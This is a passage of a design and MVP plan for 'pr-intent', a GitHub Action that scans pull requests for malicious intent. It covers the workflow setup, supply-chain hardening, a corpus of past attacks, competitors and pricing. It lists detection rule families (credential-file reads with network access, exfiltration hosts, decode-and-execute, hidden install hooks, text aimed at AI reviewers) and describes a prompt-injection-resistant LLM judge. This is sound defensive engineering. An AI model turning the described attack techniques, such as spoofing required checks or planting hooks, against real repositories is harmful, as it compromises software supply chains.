- The stack agent warned against `pull_request_target` because GitHub warns against it. GitHub's warning targets workflows that *check out and run* PR code. Ours never does: it reads the diff through the API as data.
- Running on `pull_request` would let any same-repo PR edit or delete the scanner, and would leave fork PRs without the LLM key.
- So `pull_request_target`, with no checkout, is the right primary trigger.
- The cost: anyone can open a PR and spend the user's LLM budget. Mitigations:
  - run the deterministic gate before any LLM call;
  - cap diff size and the number of runs per author;
  - use `concurrency` with cancel-in-progress.

**Remaining spoofing hole:** a check produced by an Action is matched by *job name*. A PR can add its own workflow containing a job with the same name that always passes ⚠ (GitHub doesn't document which of two same-name checks wins). Only org required workflows or an App's expected-source check close this hole. Document it as a tiered setup:

| Setup | Who | Tamper resistance |
|---|---|---|
| Repo workflow + repo required check | Free/OSS | Resists casual edits; spoofable by a determined same-repo attacker |
| Org ruleset "Require workflows to pass" with a central repo | Team or Enterprise Cloud ([since 2025-06-16](https://github.blog/changelog/2025-06-16-organization-rulesets-now-available-for-github-team-plans/)) | Strong |
| GitHub App with an expected-source required check | v2 | Strongest |

### 5.2 Install snippet (single repo)

```yaml
# .github/workflows/pr-intent.yml          ("pr-intent" is a placeholder name)
name: pr-intent
on:
  pull_request_target:                     # runs the DEFAULT-branch copy; the PR can't edit it
    types: [opened, synchronize, reopened, edited, ready_for_review]
  merge_group:                             # verify-only; otherwise a merge queue stalls
permissions: {}
concurrency:
  group: pr-intent-${{ github.event.pull_request.number || github.ref }}
  cancel-in-progress: true
jobs:
  scan:
    name: pr-intent                        # the required-check name
    runs-on: ubuntu-latest                 # never self-hosted for untrusted PRs
    timeout-minutes: 10
    permissions:
      contents: read                       # policy at default-branch SHA + diff via API
      pull-requests: write                 # sticky summary comment
      checks: write                        # check run + annotations on the head SHA
    steps:
      # NO actions/checkout: PR code is never on disk or executed
      - uses: OWNER/pr-intent@<full-40-char-sha> # v0.1.0
        with:
          llm-api-key: ${{ secrets.PR_INTENT_LLM_KEY }}   # optional; omitted = deterministic only
          fail-on: high
          on-unscannable: fail
```

**Rules the Action follows internally:**
- Read PR fields from the live API, never through `${{ }}` in a shell ([script injection](https://docs.github.com/en/actions/concepts/security/script-injections)).
- Wrap any echoed PR or LLM text in `::stop-commands::<random>`.
- Never write LLM output to `$GITHUB_ENV`.
- On `edited`, rescan only when the title or body changed.
- Key verdicts on (head SHA, title/body hash, policy SHA).
- Note: required workflows don't re-run on `edited`.

**For public repos:** since 2026-12-02 the user must add an Actions event policy that allows `pull_request_target` for **this workflow file only**. Document it prominently, because it is the first install snag every OSS user will hit.

### 5.3 Outputs

- **Check run through the API**, on `pull_request.head.sha`:
  - file annotations, 50 per request, appended with updates;
  - summary up to 65,535 characters;
  - conclusion `action_required` when the PR can't be scanned.
  - Workflow-command annotations are capped at about 10 per type per step, so don't rely on them.
- **One sticky summary comment** for the "claims X / actually does Y" narrative, edited in place and keyed by a hidden marker.
- **Job summary:** for debugging only, because reviewers don't look at it.
- **SARIF (optional):** code scanning is free on public repos, but private repos need **GitHub Code Security** ([features](https://docs.github.com/en/code-security/getting-started/github-security-features)). Intent mismatches fit SARIF poorly, so keep it secondary.

### 5.4 Overrides

- **MVP:** use the **ruleset bypass list**. It is built in, audited, and the PR author cannot spoof it.
- **If a `/approve-risk` command is added later:**
  - handle it in a default-branch `issue_comment` workflow;
  - check that the sender has maintain or admin access through the API, not `author_association`;
  - require that the sender is neither the PR author nor the last pusher;
  - bind the approval to the head SHA, so a new push revokes it;
  - never feed comment text to a shell or the LLM.

### 5.5 Supply chain of the Action itself (tj-actions is the cautionary tale)

- **Packaging:**
  - **as built (week 3):** a bash composite action (the Action targets Linux only). It picks the platform asset of the release matching its own version, and runs it only if `gh attestation verify` passes. That check requires our `release.yml` as the signer, the release tag as the source ref, and a GitHub-hosted runner;
  - this replaced the planned node24 shim with a SHA-256 manifest committed in the action repo. A manifest cannot be committed under the same tag whose build produces the hashes; attestations bind the binary to the tag and workflow instead;
  - no Docker (slow, and [fails on `ubuntu-slim`](https://docs.github.com/en/actions/reference/runners/github-hosted-runners));
  - Node 20 was removed from runners on 2026-09-23 ([changelog](https://blog.github.com/changelog/2026-09-24-node-20-is-no-longer-available-in-github-actions/)).
- **Releases:**
  - [immutable releases](https://github.blog/changelog/2025-10-28-immutable-releases-are-now-generally-available/);
  - [artifact attestations](https://docs.github.com/en/actions/concepts/security/artifact-attestations) built in a reusable workflow, for SLSA Build L3;
  - a tag ruleset on `v*` (create only, through the release environment, no updates);
  - a two-person release environment;
  - OIDC only, no personal access tokens.
- **Users pin the full SHA** with a `# vX.Y.Z` comment and update it through Dependabot or Renovate. The Action has no nested `uses:`, so it is compatible with [SHA-pinning policy](https://github.blog/changelog/2025-08-15-github-actions-policy-now-supports-blocking-and-sha-pinning-actions/) and [workflow lockfiles](https://github.blog/changelog/2026-10-28-github-actions-workflow-lockfiles-are-generally-available).
- **Egress:** document that the only runtime egress is `api.github.com` plus the configured LLM host, so users can allowlist them.
- Run zizmor on the project's own workflows, and ship an SBOM and a SECURITY.md.

### 5.6 What would actually have stopped HashiCorp (ship this as `pr-intent audit` plus docs)

| Control | Effect | Plan availability |
|---|---|---|
| Push ruleset restricting `.github/workflows/**` | **Prevents** the push | Private repos on Team; private and internal on Enterprise. **Not available for public repos** |
| [Workflow execution protections](https://github.blog/changelog/2026-09-17-workflow-execution-protections-in-github-actions-generally-available/) (actor/event rules, GA 2026-09-17) | **Prevents** the run | ⚠ tier unclear |
| Runner group limited to selected workflows | Keeps new workflows off privileged runners | ⚠ tier unclear |
| OIDC/Vault trust bound to `job_workflow_ref` + `ref` or `environment` ([claims](https://docs.github.com/en/actions/reference/security/oidc)) | Token is minted, but Vault **rejects** it | All plans |
| Secrets and cloud trust only through environments with branch policies | Jobs on other branches get nothing | Required reviewers on private repos are Enterprise-only |

`pr-intent audit` (MVP, run against the default branch) flags:
- `push` triggers on non-default branches or wildcard globs combined with `id-token: write`, secrets or self-hosted runners;
- PR-triggered workflows that execute PR code while holding secrets;
- unpinned `uses:`;
- the OIDC and Vault trust checklist, printed for the user to work through.

This overlaps with zizmor. Embed zizmor's crates, or recommend running it alongside, rather than reimplementing it.

**v2 GitHub App:**
- Webhooks for `push`, `create` and `workflow_job` alert when a workflow appears or changes off the default branch. This is detection after the fact.
- A **custom deployment protection rule** ([docs](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/create-custom-protection-rules), public preview) holds environment secrets until the scan passes. That would have defused the HashiCorp `init()` payloads, *provided* that secrets and cloud trust are reachable only through environments. This is the strongest differentiator on the roadmap.

### 5.7 Plan-tier cheat sheet

| Feature | Free | Team | Enterprise Cloud |
|---|---|---|---|
| Repo rulesets / required checks | Public repos (Pro: private too) | Yes | Yes |
| Org rulesets with required workflows | No | Yes | Yes |
| Push rulesets (file paths) | No | Private repos | Private + internal repos |
| Merge queue | Public org repos | Public org repos | Public + private |
| SARIF in private repos | No | Buy Code Security | Buy Code Security |
| Artifact attestations in private repos | No | No | Yes |

### 5.8 Portability

- **GitLab:** fork MR pipelines use the fork's `.gitlab-ci.yml`, and requiring an external status check needs Ultimate.
- **Bitbucket Cloud:** cannot require a check by name.
- **So both need the webhook / App model.** Keep the core platform-neutral (diff + metadata + policy → verdict) so the Action, the App and a GitLab adapter are all thin wrappers.

---

## 6. Language and stack: **Rust** (runner-up: Go)

| Criterion (weight) | Rust | Go | TypeScript | Python |
|---|---|---|---|---|
| Action install/startup (15%) | 4 | 4 | 5 | 2 |
| Cross-platform incl. arm64/Windows/ubuntu-slim (10%) | 5 | 3 (cgo for tree-sitter) | 5 | 3 |
| **Parsing: tree-sitter, ast-grep, YAML spans, shell (25%)** | **5** | 3 | 3 (WASM slow, NAPI postinstall) | 3 |
| GitHub client (5%) | 3 | 5 | 5 | 4 |
| LLM SDKs (5%) | 3 (no official SDK; a thin client is easy) | 5 | 5 | 5 |
| **Supply chain/provenance (20%)** | 4 | **5** | 2 (npm after Shai-Hulud) | 2 |
| Solo velocity (10%) | 3 | 3 | 4 | 4 |
| Contributor pool (10%) | 4 | 5 | 4 | 4 |
| **Weighted** | **4.15** | 3.95 | 3.70 | 3.00 |

**Why Rust wins:**
- The product's core is multi-language parsing, and Rust already has an integrated stack on `tree-sitter` 0.27:
  - **ast-grep** 0.51 (`ast-grep-core`/`config`/`language`), with a YAML rule format contributors can write without knowing Rust;
  - **zizmor's crates** (`yamlpath`, `github-actions-models`, `github-actions-expressions`; MIT), giving span-accurate workflow parsing.
- One static binary works everywhere.
- `cargo-deny`, `cargo-auditable` and `cargo-vet` keep the roughly 170-crate lean dependency graph auditable.
- cargo is already on this machine.

**When Go would win instead:** if supply-chain defaults outweigh parsing. Go has actionlint as a library and mvdan/sh, the best shell parser available. Its costs are cgo for tree-sitter and having to build a rule engine yourself.

**Key crates** (pin with `=` and commit `Cargo.lock`):
- `tree-sitter` 0.27.2 + grammars (go, javascript, typescript, python, bash, yaml, rust, java, make)
- `ast-grep-*` 0.51.3
- zizmor's crates 1.33.1 (pin exactly; they are versioned with zizmor)
- `yaml_serde` 0.10.x, the maintained serde_yaml fork
- `serde_json`, `toml`, `clap`, `regex`, `globset`, `schemars`
- `ureq` 3.x with rustls+ring: sync HTTP for GitHub and the LLMs, no tokio
- `insta` for snapshot tests over the corpus

**Deferred:**
- `octocrab` (until the App server).
- `serde-sarif`: hand-write the roughly 10 SARIF structs instead.
- SigV4 signing for Bedrock: Bedrock's `bedrock-mantle` endpoint accepts the Anthropic Messages body with a bearer token, so two wire adapters cover everything:
  - **Anthropic Messages:** Claude API, Bedrock-mantle, Vertex `:rawPredict`, Foundry.
  - **OpenAI-compatible:** OpenAI, Azure, Ollama, vLLM, LiteLLM.

**Layout:**
```
crates/core/     diff model, file classifier, capability taxonomy, analyzers
                 (gha/, shell/, lang/ via ast-grep, manifests/, docker/, make/), scoring. No network I/O.
crates/llm/      provider trait, anthropic + openai-compatible adapters, prompts, verdict schema
crates/github/   thin REST client: PR metadata/files, check runs, sticky comment
crates/cli/      `scan --base --head` · `pr <url>` · `audit` · `action` mode · SARIF/markdown/JSON output
rules/           ast-grep YAML rules with metadata {capability, severity, confidence, intent_hints}
action.yml       composite action; action/install.sh (verified download) + action/scan.sh
corpus/          malicious/ + benign/ fixtures: {pr.json, diff.patch, expected.json}
```

**Config** (`.github/pr-intent.yml`, **always read at the default-branch SHA**):
```yaml
version: 1
mode: warn                 # warn | block
fail-on: high
llm:
  provider: anthropic      # anthropic | openai | openai-compatible | bedrock | vertex
  model: claude-sonnet-5-5
  api-key-env: ANTHROPIC_API_KEY
  send: diff               # diff | findings-only | off   (findings-only = no code leaves the runner)
  max-input-tokens: 60000
network: { allowed-hosts: ["*.github.com", "proxy.golang.org"] }
paths:   { roles: { "testdata/**": fixture } }
allow:   []                # baseline exceptions, reviewed via CODEOWNERS
```

---

## 7. MVP plan (about 4 weeks, solo)

> **Status (2026-12-11): week 2 done; week 3 started.** See the notes below the table.
>
> **Week 3 so far:**
> - **Release pipeline** (`release.yml`):
>   - triggered by a tag push;
>   - creates a draft, then builds static musl binaries for x86_64 and aarch64;
>   - packages them as `.tar.gz` and `.deb` (cargo-deb);
>   - attests build provenance when the repository is public;
>   - adds `SHA256SUMS`, then publishes, so it is compatible with immutable releases.
> - **Composite Action** (root `action.yml`). The design changed: it is a bash composite action instead of a node24 shim, because the Action targets Linux only.
>   - It verifies the release binary with `gh attestation verify` (signer workflow, source tag, no self-hosted runners) instead of a committed SHA-256 manifest. A manifest cannot be committed under the same tag it describes.
>   - It fetches PR commits as objects, deepening shallow clones until the merge base is found.
>   - It reports through escaped annotations and a job summary.
>   - CI dogfoods it on this repository's PRs.
> - **CLI:** `--github-event` reads PR metadata from the event file, so a PR body larger than 128 KB cannot break argument passing and PR text never touches the shell. `--format github` added; `sanitize` now escapes line feeds.
> - **Still to do:** the check-run API, the `audit` subcommand, and PR-files-API ingestion. The sticky PR comment shipped in v0.2.0.
>
> **AI review, first version (2026-12-12):** Judge A from §4.2.
> - **What it is:** per-excerpt calls on diff hunks with head line numbers. It never sees PR text, and uses nonce-fenced untrusted input.
> - **Output:** strict JSON parsing, with one retry and then A0 "unavailable".
> - **Severity:** raise-only. MEDIUM alone, HIGH only when a rule finding sits on the cited lines, LOW when the citations can't be checked.
> - **How it is called:** pr-intent runs an adapter command, so the binary stays network-free.
>   - The Copilot CLI adapter is pinned by version and sha512 with a cooldown, and runs with no tools, no MCP, no instructions and an env holding only its token.
>   - An OpenAI-compatible adapter covers everything else.
> - **Not built yet:** Judge B (the consistency judge) and the response cache.
>
> **Week 1:**
> - **Built:** workspace; CI with fmt, clippy, tests, cargo-deny and zizmor; diff ingestion from fixtures and local git; file classifier; intent parser; W1–W11 workflow rules; S1–S7/X1 shell rules; 19-fixture corpus.
> - **Replayed:** 1,161 real CI commits with 0% FAIL and 0.9% WARN (`scripts/replay.sh`).
> - **Moved to week 3:** `dist init` and PR files API ingestion, alongside the rest of the GitHub client and release pipeline.
> - **Design change:** a hand-written shell lexer instead of tree-sitter-bash, which silently merged statements on valid scripts.

| Week | Deliverable |
|---|---|
| 1 | Cargo workspace, CI with zizmor and cargo-deny, and `dist init`. Diff ingestion from local `git diff` or the PR files API. File-role classifier. **Workflow analyzer** (W1–W11) with yamlpath spans and tree-sitter-bash over `run:` (S1–S7). 15 corpus fixtures, including HashiCorp- and tj-actions-style cases. |
| 2 | ast-grep rule loader and about 40 rules (H, O, N, L, B families). Manifest and lockfile analyzers. Capability-diff JSON. **Intent scope table (§3.2)** and verdict logic. Corpus grown to about 40 fixtures, including benign look-alikes (honestly described telemetry, legitimate postinstall, Go `init()` driver registration). |
| 3 | GitHub reads, check run + annotations, sticky comment, job summary. Composite Action with attestation-verified install. `audit` subcommand. Release pipeline: immutable releases, attestations, `SHA256SUMS`. Test matrix: ubuntu x64/arm64 and ubuntu-slim (the Action is Linux-only, see §10). **Tag v0.1.0: deterministic only.** |
| 4 | `replay` command over about 200–1,000 historical public PRs to measure the benign false-positive rate. Precision/recall report on the corpus. Tune severities and path roles. Docs: threat model, required-check setup tiers (§5.1), and the event-policy opt-in for public repos. Dogfood. **v0.1.x hardening.** |
| later | LLM "what is this PR really?" layer (§4): an independent description of the diff compared against the claim; raise-only. Model access per §4.4: Copilot via the built-in token first, then BYOK. Ships after the benchmark exists. |

> **Week 2 (2026-12-11):**
> - **Source analyzer:**
>   - Covers JS/TS, Python, Go, Rust, Ruby, PHP, JVM, C-family, Lua, PowerShell and Perl.
>   - **Design change:** a per-language comment/string lexer plus API patterns instead of ast-grep. This keeps tree-sitter's C toolchain and silent error recovery out of the binary, for the same reason the shell analyzer is hand-written.
>   - Severity comes from *when* code runs: runtime, test, build, install, IDE, git hook, agent or CI.
>   - Rules:
>     - C1–C6: network, processes, environment, credential files, decode-and-execute, OIDC.
>     - X2: environment or credentials together with network access.
>     - N1: exfiltration hosts and raw IPs.
>     - O4–O6: entropy, mangling, eval.
>     - H1: Go `init`/`TestMain`.
>     - Command strings passed to process APIs are shell-analyzed.
> - **Hooks (H2–H10):** npm/composer lifecycle scripts (and the repository files they run), `.pth`, `build.rs`/`.cargo/config`, Makefile/autotools/CMake/Dockerfile, Gradle wrappers, git hooks and `.gitattributes`, devcontainers, VS Code tasks and settings, pre-commit, and AI-agent hooks, MCP servers and instruction files.
> - **Dependencies:**
>   - L1–L4: lockfile hash swaps, new download hosts, source swaps, lockfile-only changes, and git/URL/fork dependencies.
>   - Lockfile formats: npm, yarn (v1 and berry), pnpm, Cargo, Go, Poetry, uv, PDM, Pipenv, Bundler and Composer.
> - **Everywhere:**
>   - O1–O3 and O5: bidi, invisible and confusable characters, and hidden code.
>   - O7: text addressed to AI reviewers, in files and in the PR text.
>   - B1/B2: binaries, including the xz pattern of a test blob plus build edits.
>   - M1/M2: `[skip ci]` on code; shell syntax in branch names, titles and file names.
> - **Scope (§3.2):** the title category raises new capabilities, and I1 flags a `docs` PR that changes code beyond comments.
>   - Moved code is recognized across files.
>   - Repository policy (`.github/pr-intent.yml`, read from the base branch only, never able to hide a critical finding) is the trusted override from §3.4.
>   - The report now includes a `capabilities` summary (the capability diff).
> - **Fixes from week 1:**
>   - 64-hex SHA-256 action pins count as pinned.
>   - Composite actions in fixture directories that no workflow references are capped at Low.
> - **Corpus:** 53 fixtures (35 malicious, 18 benign). Replay over all commits: see the README.
> - **Reviewed** with the `pr-review` skill before commit. It found six problems, all fixed with regression tests:
>   - lockfiles over 2 MiB skipped L1/L2 (lockfiles now get a 64 MiB limit, and anything larger is U1 High);
>   - code in `fixtures/` was never analyzed;
>   - `npm run <x>` and Composer `@x` indirection hid install scripts;
>   - non-ASCII lockfile keys panicked;
>   - the policy was read from the merge base instead of the base tip;
>   - a quadratic lexer path.

**Out of scope for v0.1–0.2:**
- GitHub App or SaaS; GitLab; LSP; autofix.
- Taint and dataflow analysis; whole-repo scanning.
- Registry and reputation lookups.
- Deep analysis of minified or binary files (flag them only).
- Signed rule packs and the paid tier.

**Dogfooding:**
- Blocking mode on the tool's own repo.
- Comment-only mode on 3–5 friendly OSS repos.
- Red-team PRs that mimic HashiCorp, tj-actions, Shai-Hulud and prt-scan.

### 7.1 Evaluation corpus and targets

**Malicious set:**
- Replays of real incidents where the commits are public:
  - xz `cf44e4b`, `6e63681`, and the Landlock commit `328c52d`;
  - tj-actions `0e58ed8`;
  - PHP `c730aa2`;
  - Ultralytics PRs #18018 and #18020;
  - HashiCorp Vault `28e1901`, go-discover #366, terraform-provider-hcp #1560, azurerm #34090 ⚠ (branches deleted, so reconstruct them);
  - hackerbot-claw `datadog-iac-scanner` #7 and #8.
- Package-malware corpora (Datadog's malicious-software-packages-dataset, ossf/malicious-packages) converted to PRs.
- Synthetic red-team PRs: every combination of {payload} × {location} × {disguise} × {evasion}.
- Published benchmarks: [MALPR-BENCH](https://arxiv.org/pdf/2608.25730) (89 malicious and 50 benign PRs) and SEVRA-Bench.

**Benign set:** at least 20k merged PRs, oversampling `.github/**` changes, Renovate and Dependabot PRs, legitimate `postinstall`, `build.rs`, binary fixtures and RTL i18n files.

| Metric | Target |
|---|---|
| FAIL rate on benign PRs | ≤ 0.1% (Datadog: 0.03%) |
| WARN rate on benign PRs | ≤ 2% overall; ≤ 5% on `.github/**` PRs |
| In-scope real-incident recall | 100% at WARN or above; ≥ 90% at FAIL |
| Floor stability under injected text | Identical by construction |
| Latency / cost | p95 < 2 min; p50 < $0.05 per PR |

---

## 8. Competitive landscape

| Tool | Delivery | Checks PR intent vs. behavior? | Malicious first-party code? | Notes |
|---|---|---|---|---|
| **Datadog Code Threat Detection / BewAIre** | SaaS, GitHub only, results to SIEM | Implicitly | **Yes** | Preview; requires Datadog Code Security ([docs](https://docs.datadoghq.com/security/code_security/static_analysis/malicious_pr_protection)). The strongest prior art |
| **Claude Approvals** custom classifiers | Claude GitHub App | Build-your-own (title + description + diff) | Build-your-own | Team/Enterprise; public beta ([docs](https://code.claude.com/docs/en/approvals-classifiers)) |
| zizmor / actionlint / poutine / Scorecard | CLI / Action | No | Workflow YAML only | Free. Embed or complement them; don't compete |
| StepSecurity Harden-Runner | Action + SaaS | No | At runtime (egress) | Misses exfiltration through logs and artifacts |
| Socket / Phylum / Endor / Aikido | App / SaaS | No | Dependencies only | All HashiCorp payloads were first-party code |
| Semgrep / CodeQL / Snyk | SAST | No | Only via custom rules | Looks for vulnerabilities, not malice |
| Apiiro PRevent | OSS App | No | Dynamic exec and obfuscation only | MIT ([repo](https://github.com/apiiro/PRevent)) |
| Arnica | SaaS | No | Behavioral anomaly | Developer profiling |
| Elastic cicd-abuse-detector | CI template + Claude | No | CI files only | ([post](https://www.elastic.co/security-labs/detecting-cicd-pipeline-abuse-with-llm-augmented-analysis)) |
| CodeRabbit / Greptile / Copilot / Bugbot / Graphite | AI reviewers | No | Vulnerabilities only | $1–10 per review; vulnerable to description framing |
| claude-code-security-review | Action, BYOK | No | No | README: "not hardened against prompt injection" |
| oss-protector, OpenGuard | Hobby OSS | Partially | Partially | Tiny projects, no traction |

**White space:**
1. Deterministic, injection-resistant extraction of capability deltas across workflows, composite actions **and** first-party hooks in every major ecosystem.
2. Mapping title claims to allowed scope.
3. Runs entirely in your own infrastructure, works with any model including local ones, and needs no SaaS.
4. Steers users toward pre-execution controls (audit now, App and deployment protection later).
5. A **public benchmark** with published false-positive and recall numbers.

**Risks:**
- GitHub folding "suspicious change" into Code Security or Copilot review.
- Claude Approvals classifiers already make a naive version of this about 15 lines of YAML.
- Datadog BewAIre reaching GA.

**Moat:** deterministic checks that hold up against prompt injection, the benchmark, running anywhere (GHES, air-gapped), and same-day IOC and rule updates after campaigns. The moat is not a prompt.

---

## 9. Monetization (no telemetry)

- **GitHub Marketplace cannot sell Actions.**
  - Paid plans are for Apps only, from a verified publisher with about 100+ installs, priced flat or per user, with a 5% fee ([docs](https://docs.github.com/en/apps/github-marketplace/selling-your-app-on-github-marketplace/pricing-plans-for-github-marketplace-apps)).
  - Use it later as a checkout channel, not at launch.
- **Lesson from gitleaks:** gitleaks-action started requiring a license for organizations, which caused backlash and forks. **Never license-gate the free Action.**
- **Bring your own key** (Anthropic, OpenAI, Bedrock, Vertex, Azure, Ollama) means you never process customer code. You're a dependency, not a subprocessor, so you can **defer SOC 2** (⚠ roughly $25–60k in year one).
- **Per-seat or per-review pricing needs metering**, which means telemetry. Sell **flat tiers per org** instead, with honor-system repo bands and an annual true-up.
- **Licenses:** Ed25519-signed keys bound to `github.repository_owner`, verified offline, sold through a merchant of record (Paddle or Lemon Squeezy) that handles VAT.

| Tier | Price (starting point) | Includes |
|---|---|---|
| Community | Free, OSS | Full engine, all rules, BYOK LLM, Action + CLI, `audit`, SARIF. Rule/IOC feed delayed about 30 days |
| Team | ~$149/mo per org (≤ 50 repos) | **Real-time signed rule and IOC feed**, org policy packs, priority issues |
| Business | ~$499/mo (≤ 300 repos) | Org-wide sentinel (scheduled scan of all branches and pushes from a central repo), retro-hunting when new IOCs appear, required-workflow kit, SIEM export |
| Enterprise | from ~$15k/yr | Self-hosted App with deployment-protection gating, GHES/air-gapped bundle, SSDF/SLSA control mapping, SLA |

**First segments:**
1. High-value OSS projects that hold signing or publish secrets (Terraform providers, CNCF projects, top npm and PyPI packages). Free tier, for credibility; Kusari's free-for-CNCF model is a precedent.
2. Mid-market cloud-native companies (100–1,000 engineers) using OIDC to cloud and self-hosted runners, with small AppSec teams fresh from tj-actions, Shai-Hulud and HashiCorp fire drills.
3. Regulated, GHES or data-sovereignty enterprises that can't send code to Datadog or CodeRabbit.

---

## 10. Decisions (confirmed 2026-12-10)

1. **Language: Rust.**
2. **License: Apache-2.0** for the core.
3. **Name: `pr-intent`.**
4. **No LLM in v0.1.** Rules carry the MVP.
   - Later, an LLM layer will answer "what is this PR *really*?" It fits the Judge A design in §4.2: the model writes its own description of the diff *without* seeing the author's, and the tool compares the two.
   - It can only raise risk.
5. **The goal is to be a required check that slows attackers down.** HashiCorp is the high-water mark for how far attackers will go, not the typical case. Most attacks are cruder, and many of them needed a *merge* to reach a release: xz, Amazon Q, PolinRider, durabletask, AsyncAPI. A required check raises the bar for that whole class. Pre-execution attacks are covered by `audit` (§5.6) and the later App.
6. **Platforms: Linux x64 and arm64 only** (decided 2026-12-11).
   - The workflow that calls pr-intent picks the runner for its check job, independent of the repo's own build matrix. That job can always run on `ubuntu-latest` or `ubuntu-slim`.
   - The core is pure Rust with no platform-specific code, so adding targets later is a matrix entry and a release target.
   - The shim fails with a clear message on other OSes, telling the user to run the check job on Linux.
   - macOS and Windows come back if we ship a local developer CLI.
   - CI tests only Linux x64 and arm64. On a private repo, macOS minutes bill at 10× and Windows at 2×.

## 11. Caveats and unverified items

- Many 2026 incident details come from vendor blogs (StepSecurity, Aikido, Socket, Wiz, CSA), and their counts often conflict. The HashiCorp bulletin HCSEC-2026-64 was not fetched directly.
- "ci: probe acceptance matrix" appears in the rosesecurity post but in no other public reporting found.
- Datadog BewAIre's recall (~87%) is derived, not published. IntelGuard's numbers are self-reported.
- Not confirmed:
  - plan tiers for workflow execution protections and runner-group workflow restrictions;
  - whether the 2026-12-02 `pull_request_target` block is enforced, and whether it affects `workflow_run`/`issue_comment`;
  - how GitHub resolves two required checks with the same name.
- LLM prices were fetched from official pages on 2026-12-10, but token counts per PR are modelled, not measured. Measure them in week 4.
- Semgrep registry rule licensing, Phylum's acquisition by Veracode, Korbit's status, and several competitor prices (StepSecurity, Qodo, Sourcery) are unverified.
- The event-stream and Amazon Q commit SHAs are unverified.
